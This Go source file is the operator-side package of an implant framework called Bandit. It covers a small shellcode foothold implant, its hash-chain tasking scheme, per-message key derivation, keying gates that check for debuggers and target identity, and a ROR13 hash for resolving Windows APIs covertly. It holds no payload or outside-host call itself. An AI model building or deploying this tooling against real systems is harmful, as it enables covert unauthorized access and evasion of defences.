// Package bandit is the build-host/controller side of the Bandit mini-implant:
// the shellcode generator, the config encoder, the C3 hash-chain ladder and the
// wire codec a handler needs to task a Bandit.
//
// Bandit is NOT a Rascal and deliberately cannot become one by accident. It is
// a position-independent beachhead of ~13 KB that is taskable, extensible
// through loadable PIC modules, and whose whole purpose is to hold a foothold
// until something larger is justified. It speaks no libp2p: the mesh begins at
// its handler.
//
// This package is NEVER imported by rascal/ — it is operator-side only, like
// pkg/tlsview, pkg/logmark and pkg/capset. The import guard in
// pkg/browserhook/importguard_test.go enforces it.
//
// # Why there is no Ed25519 in Bandit
//
// Every other non-mesh plane in this repository (pkg/polling, pkg/lots,
// pkg/teamsc2) accepts any command that decrypts under a PSK-derived key, so a
// PSK leak is remote code execution on every implant. Bandit does not inherit
// that. Tasking authority is a SHA-256 hash chain (the "C3" model):
//
//	s          = 32 random bytes, operator-side only
//	T[0]       = s,  T[i+1] = SHA256(T[i])
//	baked head = T[N]
//	task k     reveals token T[N-k]
//
// Bandit accepts a task only if SHA256^j(token) == head for some j in 1..64,
// then sets head = token. Consequences:
//
//   - A PSK/reg_key leak lets an attacker READ results and impersonate the
//     agent TO the handler. It does not let them run anything on the host.
//   - A captured Bandit holds a SPENT head. Forging the next token needs a
//     SHA-256 preimage.
//   - The cost is ~0 bytes of implant code (SHA-256 is needed anyway) where
//     Ed25519 verification would have been +4-6 KB in freestanding C, with no
//     OS primitive to borrow (CNG has no Ed25519).
//
// The honest limits are in RestGaps() and are not small — read them before
// deploying anything.
package bandit

import (
	"crypto/sha256"
	"fmt"

	"internal/sync-mesh/pkg/keyderiv"
)

// ABI is the config/module ABI version. It must match BANDIT_ABI in
// bandit-src/core/bandit.h; TestABIMatchesTheHeader checks that it does.
const ABI = 1

// Field caps, mirroring bandit-src/core/bandit.h.
const (
	HostMax = 96
	PathMax = 96
	PipeMax = 96
	GateMax = 32
)

// Transport selectors.
const (
	TransportHTTP  = 0 // WinHTTP (windows) / plaintext HTTP over a raw socket (linux)
	TransportLocal = 1 // named pipe (windows) / AF_UNIX (linux)
)

// Config flags.
const (
	FlagJitter   = 0x01
	FlagFallback = 0x02
)

// Keying gate flags. Semantics mirror pkg/evasion/keying.go, including the
// distinction between a FAILED gate and a SKIPPED one: a fact the target cannot
// answer (CPU count unavailable, domain join unknowable on Linux) does not
// abort the implant, it is skipped. A gate that silently became a no-op is a
// worse outcome than one that says it could not be evaluated.
const (
	GateDomain   = 0x01
	GateNoDebug  = 0x02
	GateHostname = 0x04
	GateUsername = 0x08
)

// RegKeyLabel is the HKDF label for the outbound key. It is derived
// OPERATOR-SIDE and the derived 32 bytes are baked into the artifact, because
// argon2id at 32 MiB cannot run in a 13 KB freestanding blob. Same trade, and
// the same disclosure, as pkg/browserhook makes for its JS payload: whoever
// recovers the artifact has this key and can read that agent's results.
const RegKeyLabel = "bandit/reg"

// ChainLabel domain-separates a chain seed stored alongside an engagement.
const ChainLabel = "bandit/chain"

// Target names a built blob under bandit-src/out/.
type Target struct {
	OS   string // "windows" | "linux"
	Arch string // "x64"
}

func (t Target) Dir() string { return t.OS + "-" + t.Arch }

func (t Target) String() string { return t.OS + "/" + t.Arch }

// Targets lists what bandit-src/build.sh produces.
func Targets() []Target {
	return []Target{
		{OS: "windows", Arch: "x64"},
		{OS: "linux", Arch: "x64"},
		{OS: "linux", Arch: "arm64"},
	}
}

// ArchesFor lists the architectures built for an OS.
func ArchesFor(goos string) []string {
	var out []string
	for _, t := range Targets() {
		if t.OS == goos {
			out = append(out, t.Arch)
		}
	}
	return out
}

// ValidTarget reports whether os/arch is a target the generator can emit.
func ValidTarget(goos, arch string) bool {
	for _, t := range Targets() {
		if t.OS == goos && t.Arch == arch {
			return true
		}
	}
	return false
}

// DeriveRegKey returns the baked outbound key for a PSK.
func DeriveRegKey(psk string) [32]byte { return keyderiv.Key32(psk, RegKeyLabel) }

// UpKey derives the per-message UP key: SHA256(regKey || ctr_le8 || 'U').
// Deriving per message is what lets Bandit carry no RNG at all — the nonce is
// fixed at zero and two frames can never share a key.
func UpKey(regKey [32]byte, ctr uint64) [32]byte {
	var m [41]byte
	copy(m[:32], regKey[:])
	putU64(m[32:40], ctr)
	m[40] = kdUp
	return sha256.Sum256(m[:])
}

// DownKey derives the per-task key: SHA256(token || 'T').
func DownKey(token [32]byte) [32]byte {
	var m [33]byte
	copy(m[:32], token[:])
	m[32] = kdDown
	return sha256.Sum256(m[:])
}

const (
	kdUp   = 0x55 // 'U'
	kdDown = 0x54 // 'T'
)

func putU64(b []byte, v uint64) {
	for i := 0; i < 8; i++ {
		b[i] = byte(v >> (8 * uint(i)))
	}
}

func getU64(b []byte) uint64 {
	var v uint64
	for i := 0; i < 8; i++ {
		v |= uint64(b[i]) << (8 * uint(i))
	}
	return v
}

func putU32(b []byte, v uint32) {
	b[0] = byte(v)
	b[1] = byte(v >> 8)
	b[2] = byte(v >> 16)
	b[3] = byte(v >> 24)
}

func getU32(b []byte) uint32 {
	return uint32(b[0]) | uint32(b[1])<<8 | uint32(b[2])<<16 | uint32(b[3])<<24
}

func putU16(b []byte, v uint16) {
	b[0] = byte(v)
	b[1] = byte(v >> 8)
}

func getU16(b []byte) uint16 { return uint16(b[0]) | uint16(b[1])<<8 }

// ror13 is the additive rotate hash the implant's export resolver uses. It is
// here so TestAPIHashConstantsMatchROR13 can recompute every H_* constant in
// bandit-src/core/win.c instead of trusting that they were typed correctly —
// a wrong hash is an unresolved API on the target and nothing else.
func ror13(s string) uint32 {
	var h uint32
	for i := 0; i < len(s); i++ {
		h = (h >> 13) | (h << 19)
		h += uint32(s[i])
	}
	return h
}

// ROR13 exposes the hash for tooling that needs to add a new API constant.
func ROR13(s string) uint32 { return ror13(s) }

// ErrNoBlob is returned when a target has not been built.
type ErrNoBlob struct{ Target Target }

func (e ErrNoBlob) Error() string {
	return fmt.Sprintf("bandit: no blob for %s — run bandit-src/build.sh %s first",
		e.Target, e.Target.OS)
}
